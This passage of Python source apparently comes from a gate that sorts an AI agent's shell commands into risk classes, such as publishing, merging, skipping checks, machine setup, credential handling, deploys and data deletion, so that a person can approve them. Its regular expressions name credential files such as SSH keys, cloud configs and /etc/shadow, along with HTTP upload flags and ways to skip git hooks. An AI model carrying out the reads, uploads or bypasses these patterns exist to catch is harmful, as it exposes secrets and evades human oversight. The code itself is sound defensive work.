              "Kinds of step: " + "; ".join(f"{k}: {v['what']}" for k, v in REPO_STEPS.items()) + ".")


# ---- Shell commands ---------------------------------------------------------------------------------------------
# A command an agent wants to run is matched against the classes below. Only classes that someone other than the
# agent may have to decide (in any preset) have patterns; everything else is left to the agent's own permission mode.

PROD = r"(?<![A-Za-z0-9])(?:prod|production|prd)(?![A-Za-z0-9])"
TEST = r"(?<![A-Za-z0-9])(?:staging|stage|stg|test|testing|tests|preview|dev|develop|development|sandbox|demo|qa|uat|local|localhost)(?![A-Za-z0-9])"
MAIN_BRANCH = re.compile(r"(?i)^(main|master|trunk|default)$")
PROD_BRANCH = re.compile(r"(?i)^(production|prod|prd|live|gh-pages)$|^(prod|production)[/-]")
# a release branch is shared like the main branch, but nothing runs from it by itself: what makes a release
# production is where it goes (5 Dec: a push to release/0.3.29 of a library was read as a change to production)
# the release branch: release, releases, release/<anything>, release-<version> (release-1.2, release-v3). A branch named
# release-<topic> (release-prov-task2) is a feature branch about a release, not the shared release branch
RELEASE_BRANCH = re.compile(r"(?i)^(release|releases)$|^(release|releases)/|^(release|releases)[-_]v?\d")
TEST_BRANCH = re.compile(r"(?i)^(staging|stage|stg|preview|dev|develop|development|test|testing|qa|uat)$|^(staging|stage|preview)[/-]")
LOCAL_HOST = re.compile(r"(?i)^(localhost|127(\.\d+){3}|\[?::1\]?|0\.0\.0\.0|host\.docker\.internal|[\w.-]+\.(localhost|test|local|"
                        r"internal|lan)|10(\.\d+){3}|192\.168(\.\d+){2}|172\.(1[6-9]|2\d|3[01])(\.\d+){2})$")
READ_VERBS = (r"list|ls|show|get|describe|view|logs?|tail|status|version|help|whoami|inspect|history|diff|top|explain|"
              r"events|export|download|cat|head|find|search|query|check|validate|plan|preview|dry-run")
DELETE_VERBS = r"delete|remove|rm|destroy|terminate|purge|deprovision|rb|drop|uninstall|unregister|kill"
REMOTE_READ = re.compile(r"(?i)^\s*[\"']?\s*(cat|tail|head|less|ls|ll|dir|df|du|free|uptime|whoami|hostname|uname|id|date|ps|"
                         r"top|htop|journalctl|dmesg|docker\s+(ps|logs|inspect|images|stats|version|info|compose\s+(ps|logs|"
                         r"config))|systemctl\s+(status|is-active|is-enabled|list-units|show)|kubectl\s+(get|describe|logs|"
                         r"top)|grep|rg|find|stat|wc|env|printenv|echo|test|which|curl\s+-s?[IL]*\s+https?://(localhost|"
                         r"127\.0\.0\.1)|ss|netstat|ip\s+(a|addr|route)|nvidia-smi|git\s+(status|log|show|diff|rev-parse))\b")
# Glue: what may stand beside a step in a command the board lets through by itself. A short list of forms that read,
# move between folders or work in the folder's own git; _glue() judges the whole part, not only how it starts
GLUE = re.compile(r"(?i)^\s*(cd|pushd|popd|set-location|sl|echo|printf|write-output|write-host|sleep|start-sleep|pwd|true|"
                  r"set\s+-\w+|ls|dir|cat|type|get-content|get-childitem|test-path|"
                  r"git\s+(status|log|diff|show|fetch|branch|rev-parse|remote|add|commit|checkout|switch|pull|stash|tag\s+-l|"
                  r"ls-files)|gh\s+(pr\s+(view|list|checks|status|diff)|run\s+(view|list|watch)|repo\s+view|"
                  r"auth\s+status|api\s+(?!.*-X)(?!.*--method)))\b")
# the forms of those commands that throw work away, point the repository elsewhere or write to GitHub: not glue
NOT_GLUE = re.compile(r"(?i)^\s*(?:git\s+(?:checkout\b.*\s(?:--|\.|-f|--force|(?-i:-B))(?:\s|$)|"
                      r"switch\b.*\s(?:--discard-changes|-f|--force|(?-i:-C))(?:\s|$)|"
                      r"branch\b.*\s(?:-d|-m|-f|-c|--delete|--move|--copy|--force)(?:\s|$)|"
                      r"remote\s+(?!-v\b|show\b|get-url\b)\S|stash\s+(?:drop|clear)\b)|"
                      r"gh\s+api\b.*\s(?:-f|--field|--raw-field|--input)(?:\s|=))")
# a redirect; group 1 is set when it goes nowhere (another stream, the null device) instead of into a file
REDIRECT = re.compile(r"(?i)[0-9*&]?>>?\s*(&[12]\b|/dev/null\b|nul\b|\$null\b)?")
# variables that change which programs a later command starts, or where it connects
RISKY_VAR = re.compile(r"(?i)^(PATH|PATHEXT|LD_\w+|DYLD_\w+|GIT_\w+|NODE_OPTIONS|NODE_PATH|PYTHONPATH|PYTHONSTARTUP|PYTHONHOME|"
                       r"BASH_ENV|IFS|PSModulePath|COMSPEC|\w*_PROXY)$")
ASSIGNED = re.compile(r"(?i)(?:^|[\s;])(?:export\s+|set\s+|\$(?:(?:env|global|script):)?)?([A-Za-z_]\w*)\s*=")
# one assignment as a command of its own: `X=1`, `export X="a b"`, `set X=1`, `$env:X = 'a'`, `$x = 5`
ASSIGN_STMT = re.compile(r"(?is)^\s*(?:(?:export|set|declare|local|readonly|typeset)\s+(?:-\w+\s+)*)?"
                         r"(?P<ps>\$(?:(?:env|global|script):)?)?(?P<name>[A-Za-z_]\w*)\s*=\s*(?P<value>.*?)\s*$")
SH_VALUE = re.compile(r"(?s)^(?:\"[^\"]*\"|'[^']*'|[^\s;&|<>()`\"']*)$")          # one word, or one quoted text
# PowerShell runs a bare word as a command (`$r = whoami`): only a number, a quoted text or a variable is a plain value
PS_VALUE = re.compile(r"(?is)^(?:-?\d+(?:\.\d+)?|\"[^\"]*\"|'[^']*'|\$(?:true|false|null)|\$(?:(?:env|global|script):)?\w+)$")
SECRET = re.compile(
    r"(?i)(^|[\\/\s\"'=:@<])(\.ssh[\\/]|\.aws[\\/]|\.azure[\\/]|\.gnupg|\.kube[\\/]config|\.docker[\\/]config\.json|"
    r"\.codex[\\/]auth\.json|" + _PC + r"[\\/]cli\.toml|" r"\.env(\.[\w.*-]*)?|\.git-credentials|\.npmrc|\.pypirc|_?\.?netrc|\.pgpass|"
    r"pgpass\.conf|\.vault-token|\.credentials\.json|credentials\.(json|ya?ml|toml|ini|txt|csv)|"
    r"application_default_credentials\.json|accessTokens\.json|msal_token_cache[\w.]*|(secrets?|credentials?)[\\/]|"
    r"secrets?\.(json|ya?ml|toml|ini|txt|env)|[\w.*-]*keys\.json|client_secret[\w.-]*\.json|"
    r"service[-_]?account[\w.-]*\.json|id_(rsa|ed25519|ecdsa|dsa)\b|[\w.*-]*\.(pem|p12|pfx|kdbx|keystore|jks|ppk|tfstate|"
    r"tfvars)\b|[\w*-][\w.*-]*\.key\b|hosts\.yml|etc[\\/](shadow|sudoers)\b)")
HTTP_TOOL = r"(?:curl|wget|http|https|xh|invoke-webrequest|iwr|invoke-restmethod|irm)(?:\.exe)?"
HTTP_WRITE = re.compile(r"(?i)(\s(-d|--data[\w-]*|-F|--form[\w-]*|-T|--upload-file|--json|--post-data|--post-file|--body-file)"
                        r"(\s|=)|\s-X\s*['\"]?(POST|PUT|PATCH|DELETE)|\s--request\s+['\"]?(POST|PUT|PATCH|DELETE)|"
                        r"\s-Method\s+['\"]?(Post|Put|Patch|Delete)|\s-InFile\s|\s-Body\s|\s(POST|PUT|PATCH|DELETE)\s+https?://|"
                        r"^\s+(?:http|https|xh)(?:\.exe)?\s+(POST|PUT|PATCH|DELETE)\s)")
BARE_HTTP_HOST = re.compile(r"(?i)(?:--url=)?[\"']?((?:[\w-]+\.)+[\w-]+|\[[0-9a-f:]+\])(?::\d+)?(?:[/?#]|$)")
HTTP_PAYLOAD = re.compile(r"(?:-d|--data[\w-]*|-F|--form[\w-]*|-T|--upload-file|--json|--post-data|--post-file|--body-file|"
                          r"(?i:-InFile|-Body|-OutFile|\(Get-Content)|[<>]|-K|--config|-o|--output|-H|--header)")
URL = re.compile(r"(?i)https?://([^/\s\"'<>:@]+@)?(\[[0-9a-f:]+\]|[\w.-]+)")


class Hit(NamedTuple):
    cls: str
    explicit: bool      # False: production only because no environment was named; a test go-ahead covers it
    what: str           # the part of the command it was read from


# simple program patterns per class (the segment starts with the program, after wrappers and assignments)
SIMPLE: dict[str, list[str]] = {
    "publish": [r"(npm|pnpm|yarn|bun)\s+publish\b", r"(python\d?(\.exe)?\s+-m\s+)?twine\s+upload\b", r"uv\s+publish\b",
                r"poetry\s+publish\b", r"flit\s+publish\b", r"hatch\s+publish\b", r"cargo\s+publish\b", r"gem\s+push\b",
                r"dotnet\s+nuget\s+push\b", r"nuget\s+push\b", r"docker\s+(image\s+)?push\b", r"docker\s+manifest\s+push\b",
                r"docker\s+buildx\s+build\b.*\s--push\b", r"docker\s+build\b.*\s--push\b", r"podman\s+push\b",
                r"helm\s+push\b", r"vsce\s+publish\b", r"ovsx\s+publish\b", r"gh\s+release\s+(create|upload|edit)\b",
                r"gh\s+repo\s+edit\b.*--visibility[\s=]+public", r"gh\s+repo\s+create\b.*\s--public\b",
                r"gh\s+gist\s+create\b", r"npm\s+dist-tag\s+add\b"],
    "new-repo": [r"gh\s+repo\s+(create|fork)\b(?!.*\s--public\b)", r"gh\s+api\b.*\s(/?orgs/[\w.-]+/repos|/?user/repos)\b"],
    "merge-pr": [r"gh\s+pr\s+merge\b", r"gh\s+api\b.*pulls/\d+/merge\b", r"glab\s+mr\s+merge\b",
                 r"az\s+repos\s+pr\s+update\b.*--status\s+completed"],
    "skip-checks": [r"git\b.*\s--no-verify\b", r"git\s+commit\b.*\s(?-i:-(?!u(?:no|normal|all)(?:\s|$))[a-mo-zA-Z]*n[a-zA-Z]*)(\s|$)",
                    r"gh\s+pr\s+merge\b.*\s--admin\b", r"gh\s+api\b.*branches/[\w./-]+/protection\b.*(-X|--method)\s*(DELETE|PUT|PATCH)",
                    r"gh\s+workflow\s+disable\b"],
    "install-software": [r"winget\s+(install|upgrade|import)\b", r"choco\s+(install|upgrade)\b", r"scoop\s+install\b",
                         r"brew\s+(install|upgrade)\b", r"(npm|pnpm|yarn|bun)\s+(i|install|add)\b.*\s(-g|--global)\b",
                         r"(npm|pnpm|yarn)\s+global\s+add\b", r"pipx\s+install\b", r"uv\s+tool\s+install\b",
                         r"pip\d?(\.exe)?\s+install\b.*\s--user\b", r"cargo\s+install\b", r"go\s+install\b",
                         r"dotnet\s+tool\s+install\b.*\s(-g|--global)\b", r"install-(module|package|script)\b",
                         r"msiexec\b", r"start-process\b.*\.(msi|exe)\b.*-verb\s+runas"],
    "machine-setup": [r"sudo\b", r"(apt|apt-get|dnf|yum|pacman|zypper|snap)\s+(install|remove|purge|upgrade|dist-upgrade|"
                      r"autoremove|-S|-R)\b", r"wsl(\.exe)?\s+.*(--install|--unregister|--set-default|--import|--update|"
                      r"--shutdown)\b", r"wsl(\.exe)?\b.*\b(sudo|apt|apt-get|dpkg|systemctl\s+(enable|disable|start|stop|"
                      r"restart|mask))\b", r"reg(\.exe)?\s+(add|delete|import)\b", r"set-executionpolicy\b",
                      r"netsh\b(?!\s+\w+\s+show)", r"(new|set|remove|enable|disable)-netfirewallrule\b",
                      r"set-mppreference\b", r"bcdedit\b", r"schtasks(\.exe)?\s+/(create|delete|change)\b",
                      r"(register|unregister|set)-scheduledtask\b", r"(shutdown|restart-computer|stop-computer)\b",
                      r"diskpart\b", r"format(\.com)?\s+[a-z]:", r"(set|new|remove)-itemproperty\b.*\b(hklm|hkey_local_machine)\b",
                      r"setx\b.*\s/m\b", r"sc(\.exe)?\s+(create|delete|config)\b", r"(new|set|remove)-service\b",
                      r"dism(\.exe)?\b", r"(enable|disable)-windowsoptionalfeature\b", r"systemctl\s+(enable|disable|mask)\b",
                      r"crontab\s+(-e|-r|\S+$)", r"chmod\b.*\s/(etc|usr|var|boot)\b", r"chown\b.*\s/(etc|usr|var|boot)\b"],
    # signing a file with a key that exists (ssh-keygen -Y sign) uses the key
    "use-credentials": [r"ssh-keygen\b.*\s(?-i:-Y)\s+sign\b"],
    # ssh-keygen -l (a fingerprint, also as -lf), -F, -H, -R and -y read keys and host keys, and -Y signs a file or
    # checks a signature: they make no key
    "create-credentials": [r"ssh-keygen\b(?!.*\s(?-i:-[a-zA-Z]*[lFHRyY][a-zA-Z]*)\b)", r"gh\s+auth\s+(login|refresh|setup-git)\b", r"az\s+login\b",
                           r"aws\s+configure\b(?!\s+(list|get))", r"aws\s+sso\s+login\b", r"gcloud\s+auth\s+(login|"
                           r"application-default\s+login|activate-service-account)\b", r"docker\s+login\b",
                           r"(npm|pnpm|yarn)\s+(login|adduser)\b", _PC + r"\s+context\s+create\b", r"doctl\s+auth\s+init\b",
                           r"gh\s+(secret|variable)\s+set\b", r"az\s+keyvault\s+secret\s+set\b",
                           r"aws\s+(secretsmanager\s+(create-secret|put-secret-value)|ssm\s+put-parameter)\b",
                           r"(vercel|netlify)\s+env\s+(add|set)\b", r"(fly|flyctl)\s+secrets\s+set\b",
                           r"wrangler\s+secret\s+put\b", r"kubectl\s+create\s+secret\b", r"heroku\s+config:set\b",
                           _PC + r"\s+ssh-key\s+create\b", r"az\s+ad\s+(sp|app)\s+create\b", r"aws\s+iam\s+create-access-key\b",
                           r"gcloud\s+iam\s+service-accounts\s+keys\s+create\b", r"(codex|claude)\s+(login|auth\s+login)\b(?!\s+status\b)"],     # "codex login status" only reads the sign-in
    "change-credentials": [r"gh\s+auth\s+(logout|token|switch)\b", r"ssh-add\b", r"gh\s+(secret|variable)\s+(delete|remove)\b",
                           r"az\s+keyvault\s+secret\s+(delete|purge|show)\b", r"az\s+account\s+get-access-token\b",
                           r"az\s+logout\b", r"aws\s+iam\s+(delete-access-key|update-access-key|update-login-profile)\b",
                           r"aws\s+secretsmanager\s+(delete-secret|get-secret-value)\b", r"gcloud\s+auth\s+(revoke|"
                           r"print-access-token|print-identity-token)\b", r"docker\s+logout\b", r"(npm|pnpm|yarn)\s+logout\b",
                           r"kubectl\s+get\s+secrets?\b.*-o\s*(yaml|json)", r"kubectl\s+delete\s+secret\b",
                           r"(fly|flyctl)\s+secrets\s+unset\b", r"(vercel|netlify)\s+env\s+(rm|remove|pull)\b",
                           _PC + r"\s+context\s+(delete|use)\b", r"cmdkey\b", r"git\s+credential(-\w+)?\s+(reject|erase|fill)\b",
                           r"(codex|claude)\s+(logout|auth\s+logout)\b"],
    "real-people": [r"send-mailmessage\b", r"sendmail\b", r"(mailx?|mutt|msmtp|swaks|ssmtp)\s",
                    r"twilio\b.*\b(send|create)\b", r"slack\s+chat\s+send\b"],      # and ISSUE_REPO, below
    "delete-data": [r"gh\s+repo\s+(delete|archive)\b", r"gh\s+release\s+delete\b", r"gh\s+api\b.*(-X|--method)\s*DELETE\b",
                    r"(dropdb|dropuser)\b", r"aws\s+s3\s+(rb|rm)\b", r"aws\s+s3api\s+delete-\w+", r"gsutil\s+(-m\s+)?rm\b",
                    r"az\s+storage\s+(blob|container|account)\s+delete\b", r"(terraform|tofu)\s+destroy\b",
                    r"pulumi\s+destroy\b", r"docker\s+(-H|--host|--context)\S*\s+\S+\s+(volume|system)\s+(rm|prune)\b"],
}
_SIMPLE = {cid: [re.compile(r"(?i)^" + p) for p in pats] for cid, pats in SIMPLE.items()}
# an issue opened in a named repository: a message to real people, unless the repository is the user's own
ISSUE_REPO = re.compile(r"(?i)^gh\s+issue\s+create\b.*\s(?:--repo|-R)[\s=]+[\"']?(?:[\w.-]+/)?([\w.-]+)/([\w.-]+)")
# what stands in front of the program: a call operator, a wrapper that starts it, an opening quote or bracket, an
# assignment. PowerShell's own options may take a value (-ExecutionPolicy Bypass), npx has options of its own (-y)
_PS_OPTION = r"(?:-(?!f(?:ile)?\b)\w+(?:\s+(?![-\"'&])\S+)?\s+)*?"
PS_OPTIONS = _PS_OPTION + r"(?:-c|-command)"         # what follows is a command line
PS_FILE = _PS_OPTION + r"(?:-f|-file)"               # what follows is a script with its own options: read by its name
_WRAP = (r"(?:&|\.|call|start|time|nohup|command|exec|env|npx(?:\s+(?:-y|--yes|-q|--quiet|--no|--no-install|"
         r"--ignore-existing|(?:-p|--package)(?:=|\s+)\S+))*|uvx|bunx|pnpm\s+dlx|pnpm\s+exec|winpty|cmd(?:\.exe)?\s+/c|"
         r"(?:powershell|pwsh)(?:\.exe)?\s+(?:" + PS_OPTIONS + r"|" + PS_FILE + r")|bash\s+-l?c|sh\s+-c)\s+|"
         r"[\"'(]\s*|[A-Za-z_]\w*=(?:\"[^\"]*\"|'[^']*'|\S*)\s+|\$env:\w+\s*=\s*(?:\"[^\"]*\"|'[^']*'|\S+)\s*;?\s*")
WRAPPER = re.compile(r"(?i)^\s*(?:" + _WRAP + r")+")
WRAPPER1 = re.compile(r"(?i)^\s*(?:" + _WRAP + r")")                 # one of them at a time (for _bare)
# More that can stand in front of a program. It is read as one more way to look at a part, so nothing that was
# recognised without it is lost: a command that runs another (timeout 60 ..., nice ..., xargs ..., wsl -d X -- ...,
# eval '...', iex '...'), a shell keyword (then ..., do ..., else ...), an opened block ({ ..., if (...) { ...,
# foreach (...) { ...), and the end of a command that ran for its output in front of the step (X=$(whoami) gh pr merge)
_MORE = (r"(?:timeout(?:\.exe)?(?:\s+(?:-[ks]\s*\S+|-v|--[\w-]+(?:=\S+)?))*\s+\d+(?:\.\d+)?[smhd]?|"
         r"nice(?:\s+(?:-n\s*-?\d+|--adjustment=-?\d+|-\d+))?|ionice(?:\s+-[cnpt]\s*\S+)*|stdbuf(?:\s+-[ioe]\s*\S+)*|setsid|"
         r"xargs(?:\.exe)?(?:\s+(?:-[0rtpx]+|-[nIPLdsEa]\s*\S+|--[\w-]+(?:=\S+)?))*|"
         r"wsl(?:\.exe)?(?:\s+(?:-d|-u|--distribution|--user|--cd)\s+\S+)*(?:\s+(?:-e|--exec|--))?(?=\s+[^-\s])|"
         r"eval|iex|invoke-expression(?:\s+-command)?|then|do|else|elif|if|while|until|!)\s+|"
         r"(?:if|elseif|while|foreach|switch)\s*\(.*?\)\s*\{\s*|"
         r"(?:(?:else|try|catch|finally|do|foreach-object|where-object|[%?])\s*)?\{\s*|"
         r"[^()]*\)\s*")
WIDE1 = re.compile(r"(?i)^\s*(?:" + _WRAP + r"|" + _MORE + r")")
# Start-Process gh -ArgumentList 'pr','merge','12': the program it starts, and its arguments
START_PROCESS = re.compile(r"(?is)^(?:start-process|saps)\s+(?:-filepath\s+)?(?P<prog>\"[^\"]+\"|'[^']+'|[^\s\"'-]\S*)(?P<rest>.*)$")
# a version tag as the thing pushed (v1.0.0, 1.2, cli-v2.1.0, pkg@1.0.0): a tag can start a release
TAG_NAME = re.compile(r"(?i)(?:[a-z][\w.]*[-@_/])?v?\d+\.\d+(?:\.\d+)*(?:[-+][\w.+-]+)?")
# docker pointed at another machine by DOCKER_HOST (not at this PC's own socket or pipe), and its commands that only read
DOCKER_AWAY = re.compile(r"(?i)\bDOCKER_HOST\s*=\s*[\"']?(?!unix:|npipe:)[\w\[]")
DOCKER_OPT_VALUE = {"-f", "--file", "-p", "--project-name", "--project-directory", "--env-file", "--profile", "-c", "--context",
                    "-H", "--host", "-l", "--log-level", "--config"}
DOCKER_READ = re.compile(r"(?i)^(?:ps|logs|images|inspect|version|info|stats|top|port|events|history|diff|search|"
                         r"(?:compose|container|image|volume|network|system|context|service|stack|node)\s+"
                         r"(?:ps|ls|list|logs|config|top|images|inspect|version|df|info|events|port))$")
# the program written with its folder, in quotes or not, or with a Windows suffix: C:\tools\gh.exe, /usr/bin/gh,
# ./node_modules/.bin/vercel, "C:\Program Files\Git\cmd\git.exe", & 'C:\x y\gh.exe', gh.exe
# (a quoted text counts as a program's path when it has no blank in it or ends in a Windows suffix; anything else in
# quotes is a command line of its own: bash -c "./deploy.sh staging/x")
_SUFFIX = r"\.(?:exe|cmd|bat|ps1|com)"
PROG_PATH = re.compile(r"(?i)^(?:[&.]\s+)?(?:"
                       r"\"(?P<dq>[^\"\s|;&<>]*[\\/][^\"\\/\s|;&<>]+|[^\"|;&<>]*[\\/][^\"\\/|;&<>]+" + _SUFFIX + r")\"|"
                       r"'(?P<sq>[^'\s|;&<>]*[\\/][^'\\/\s|;&<>]+|[^'|;&<>]*[\\/][^'\\/|;&<>]+" + _SUFFIX + r")'|"
                       r"(?P<path>(?:[A-Za-z]:|~|%\w+%)?[\\/]?(?:[\w.~+-]+[\\/])+[\w.+-]+)|"
                       r"(?P<name>[\w.+-]+?" + _SUFFIX + r"))(?=\s|$)")
PROG_SUFFIX = re.compile(r"(?i)" + _SUFFIX + r"$")
HEREDOC_SHELL = re.compile(r"(?i)^(?:bash|sh|zsh|dash|ksh)(?:\s+-[a-z]+)*\s*$")      # a shell that reads its commands from a here-document
# a here-document: the body goes out, the rest of the line that opens it stays (`python - <<'PY' && git push`)
HEREDOC = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_]\w*)\1(?P<rest>[^\n]*)\n(?P<body>.*?)\n\s*\2\s*(?=\n|$)", re.S)
# a quoted text that is only a message (a commit message, a pull request's title and body). The one-letter options
# are read in their own case: -m "..." (also -am) is a message, -f "environment=production" is not
QUOTED_MSG = re.compile(r"(?s)(?P<opt>\s(?:(?i:--message|--body|--title|--notes|--subject|--description|-Body|-Message)|"
                        r"-[a-zA-Z]{0,3}m|-F|-b|-t)(?:\s+|=))(?P<text>\"(?:[^\"\\]|\\.)*\"|'[^']*')")
MARK = "\x00"                                        # stands where a message text was taken out: \x00<number>\x00
_MARKED = re.compile(MARK + r"(\d+)" + MARK)
BUILD_ENV = re.compile(r"(?i)\bNODE_ENV\s*=\s*[\"']?(?:production|prod)[\"']?")      # a build mode (see BUILD_MODE)
# a lone & between two commands (not &&, >&, &>, |&)
AMP = re.compile(r"(?<![&<>|])&(?![&>|])")
SPLIT = re.compile(r"&&|\|\||[;\n|`]|\$\(|(?<=\s)&(?=\s)")
DEPLOY_TOOLS = re.compile(
    r"(?i)^(?P<prod>(fly|flyctl)\s+(deploy|launch|scale|machine\s+(update|restart))|firebase\s+deploy|wrangler\s+(deploy|publish|"
    r"pages\s+deploy|d1\s+migrations\s+apply)|heroku\s+(container:release|releases:rollback|ps:scale|run|pg:\w+)|"
    r"git\s+push\s+heroku|railway\s+(up|deploy)|render\s+deploys?\s+create|netlify\s+deploy\b.*\s--prod\b|"
    r"vercel\b.*\s--prod\b|vercel\s+(promote|rollback|alias)|(npm|pnpm|yarn|bun)\s+(run\s+)?(deploy|release|rollout|"
    r"migrate)[\w:.-]*|make\s+(deploy|release|rollout|migrate)[\w:.-]*|just\s+(deploy|release)[\w:.-]*|"
    r"(\.{0,2}[\\/])?[\w./\\-]*(deploy|rollout|release|go-?live)[\w.-]*\.(ps1|sh|py|cmd|bat|js|mjs|ts)(?![\w.-])|"
    r"(python\d?|py|node|bash|sh|pwsh|powershell)(\.exe)?\s+(-\w+\s+)*[\w./\\-]*(deploy|rollout|release|go-?live)[\w.-]*\."
    r"(ps1|sh|py|js|mjs|ts)(?![\w.-])|kubectl\s+(apply|rollout\s+(restart|undo)|set|scale|delete|patch|replace|create|edit|drain|"
    r"cordon|exec|cp)|helm\s+(install|upgrade|rollback|uninstall|delete)|ansible-playbook|ansible\s|"
    r"docker\s+(stack\s+deploy|service\s+(update|create|rm|scale))|argocd\s+app\s+(sync|rollback|set|delete)|"
    r"(az|az\.cmd)\s+(webapp|functionapp|containerapp|staticwebapp|spring|aks|acr\s+task|deployment)\s+.*\b(deploy\w*|up|update|"
    r"restart|stop|start|swap|create|config\w*|set)\b|aws\s+(deploy|ecs\s+update-service|lambda\s+update-function-\w+|"
    r"cloudformation\s+(deploy|update-stack|create-stack)|elasticbeanstalk\s+\w+|amplify\s+\w+|s3\s+(sync|cp|mv)\s.*s3://|"
    r"apprunner\s+\w+)|gcloud\s+(run\s+(deploy|services\s+update)|app\s+deploy|functions\s+deploy|builds\s+submit)|"
    r"gh\s+workflow\s+run\b|gh\s+api\b.*/dispatches\b|"
    r"(alembic|flask\s+db|prisma\s+migrate\s+deploy|knex\s+migrate:latest|rails\s+db:migrate|"
    r"(python\d?(\.exe)?\s+)?manage\.py\s+migrate|dotnet\s+ef\s+database\s+update|flyway\s+migrate|liquibase\s+update)"
    r"(?=.*(" + PROD + r"|" + TEST + r"|--url|--database-url|DATABASE_URL)))|"
    r"(?P<prev>vercel(\s+deploy)?\b|netlify\s+deploy\b|surge\b|"
    r"docker\s+(-H|--host|--context)(\s+|=)\S+|DOCKER_HOST=)")
# a script DEPLOY_TOOLS reads as a deploy by its name, and a name that says it only checks one (check_release.py)
DEPLOY_SCRIPT = re.compile(r"(?i)[^\s\\/\"']*(?:deploy|rollout|release|go-?live)[\w.-]*\.(?:ps1|sh|py|cmd|bat|js|mjs|ts)\b")
CHECK_SCRIPT = re.compile(r"(?i)^(?:check|verify|validate|test|lint|audit|inspect|preflight|dry-?run)[-_.]")
# The other words of such a name say what the script does with a release or a deploy (see _name_says_other):
#   NAME_READS   in front: it only reads or checks one                list_releases.py, show-deploy.sh, checkRelease.js
#   NAME_MAKES   in front of "release": it makes one's files here     sign_release.py, build-release.sh
#   NAME_ABOUT   the last word, behind it: a text about one, a check  release_notes.py, deploy_status.sh, rollout-check.py
#   NAME_TESTS   the last word, behind it, in a code file: its tests  release_test.py, deploy.spec.ts
#   NAME_MORE    anywhere: it also sends something out or hands out a key, so the name excuses nothing
#                                                                     build_and_release.sh, print_deploy_token.py
NAME_DEPLOY = re.compile(r"deploy|rollout|release|golive")
NAME_READS = frozenset("list show print get diff compare plan check verify validate test lint audit inspect preflight "
                       "dryrun".split())
NAME_MAKES = frozenset("sign build pack package bundle hash checksum".split())
NAME_ABOUT = frozenset("notes note changelog checklist check checks status info summary report diff history log logs "
                       "verify validate lint audit smoke dryrun".split())
NAME_TESTS = frozenset("test tests spec".split())
NAME_MORE = frozenset("and then plus to publish push upload ship promote tag prod production live key keys token tokens "
                      "secret secrets password credentials".split())
CODE_FILE = re.compile(r"(?i)\.(?:py|js|mjs|ts)$")
# all that follows a script is a question for its help text: nothing is deployed
HELP_ONLY = re.compile(r"(?i)^\s*(?:--help|-h|--version)\s*(?:\d?>&?\s*\S+\s*)*$")
WORKFLOW_DEPLOYS = re.compile(r"(?i)deploy|release|publish|rollout|promote|ship|migrat|go-?live|provision")
CLOUD = re.compile(r"(?i)^(?P<tool>az|az\.cmd|aws|gcloud|" + _PC + r"|doctl|linode-cli|vultr-cli|vultr|scw|oci|ibmcloud|exo)(\.exe)?\s+(?P<rest>.+)$")
CLOUD_LOGIN = re.compile(r"(?i)^(login|logout|configure|auth|sso|account\s+(set|clear)|context|config\s+set|init)\b")
IAC = re.compile(r"(?i)^(terraform|tofu|pulumi|terragrunt|cdk|bicep|az\s+bicep)(\.exe)?\s+(?P<verb>apply|up|import|refresh|"
                 r"deploy|state\s+(rm|mv|push)|taint|untaint)\b")
REMOTE = re.compile(r"(?i)^(?P<tool>ssh|scp|sftp|rsync|mosh|plink|pscp|enter-pssession|invoke-command|new-pssession)(\.exe)?\s+(?P<rest>.+)$")
HOSTISH = re.compile(r"(?i)(?:[\w.-]+@)?(\[[0-9a-f:]+\]|[A-Za-z0-9][\w.-]*\.[A-Za-z]{2,}|\d+(?:\.\d+){3}|[A-Za-z][\w-]{1,}):?")


def _is_unc(p: object) -> bool:
    s = str(p or "").strip().strip('"')
    return s.startswith(("\\\\", "//"))


def head_branch(cwd: str) -> str:
    """The branch checked out in a folder, read from its .git files (no program is started); '' when unknown."""
    if not cwd or _is_unc(cwd):
        return ""
    try:
        p = pathlib.Path(cwd)
        for d in [p, *p.parents][:12]:
            g = d / ".git"
            if g.is_dir():
                head = g / "HEAD"
            elif g.is_file():
                m = re.match(r"gitdir:\s*(.+)", g.read_text(encoding="utf-8", errors="replace").strip())
                if not m or _is_unc(m.group(1)):
                    return ""
                gd = pathlib.Path(m.group(1).strip())
                head = (gd if gd.is_absolute() else d / gd) / "HEAD"
            else:
                continue
            m = re.match(r"ref:\s*refs/heads/(.+)", head.read_text(encoding="utf-8", errors="replace").strip())
            return m.group(1).strip() if m else ""
    except (OSError, ValueError):
        return ""
    return ""


# "production" as a build mode says how a program is built, not where it runs: on a remote test server,
# NODE_ENV=production npm run build is not production (the host, a path or one of the user's own production names
# says that). Settings that pick a production database or configuration (RAILS_ENV and the like) stay production.
BUILD_MODE = re.compile(r"(?i)\bNODE_ENV\s*=\s*[\"']?(?:production|prod)[\"']?|"
                        r"\b(?:npm|pnpm|yarn|bun)\s+(?:ci|i|install|add|prune)\b[^;&|]*?\s--(?:prod(?:uction)?|only[= ]prod(?:uction)?)\b|"
                        r"\s--mode[= ]production\b|\s--configuration[= ](?:production|release)\b")


def _words(seg: str) -> list[str]:
    """A command segment as words, quotes taken off (a plain split: enough to find a program's sub-commands)."""
    return [w.strip("\"'") for w in re.findall(r"\"[^\"]*\"|'[^']*'|\S+", seg)]


def _prog(words: list[str]) -> str:
    """The program a command starts: its name without a folder in front and without a Windows suffix."""
    return PROG_SUFFIX.sub("", re.split(r"[\\/]", words[0])[-1].lower()) if words else ""


def _plain_assignment(part: str) -> re.Match[str] | None:
    """The part is one assignment of a plain value and nothing else: `X=1`, `export X="a b"`, `$env:X = 'a'`."""
    a = ASSIGN_STMT.match(part)
    return a if a and (PS_VALUE if a.group("ps") else SH_VALUE).match(a.group("value")) else None


def _bare(part: str, wide: bool = False) -> str:
    """A command with its wrappers off and the bare name of its program in front: `& "C:\\Program Files\\GitHub
    CLI\\gh.exe" pr merge 12`, `/usr/bin/gh pr merge 12` and `gh.exe pr merge 12` are all `gh pr merge 12`. So is
    `$out = gh pr merge 12`: PowerShell runs what stands as the value.
    wide: also what stands behind a command that runs another, a shell keyword or an opened block (WIDE1), and the
    program Start-Process starts, with its arguments: `timeout 60 gh pr merge 12`, `then gh pr merge 12`,
    `if ($ok) { gh pr merge 12 }` are all `gh pr merge 12` (with whatever closes the block behind it)."""
    s = part
    for _ in range(16 if wide else 12):
        s = s.lstrip()
        a = ASSIGN_STMT.match(s)
        p = PROG_PATH.match(s)
        sp = START_PROCESS.match(s) if wide else None
        if a and a.group("ps") and not PS_VALUE.match(a.group("value")):
            new = a.group("value")
        elif sp:
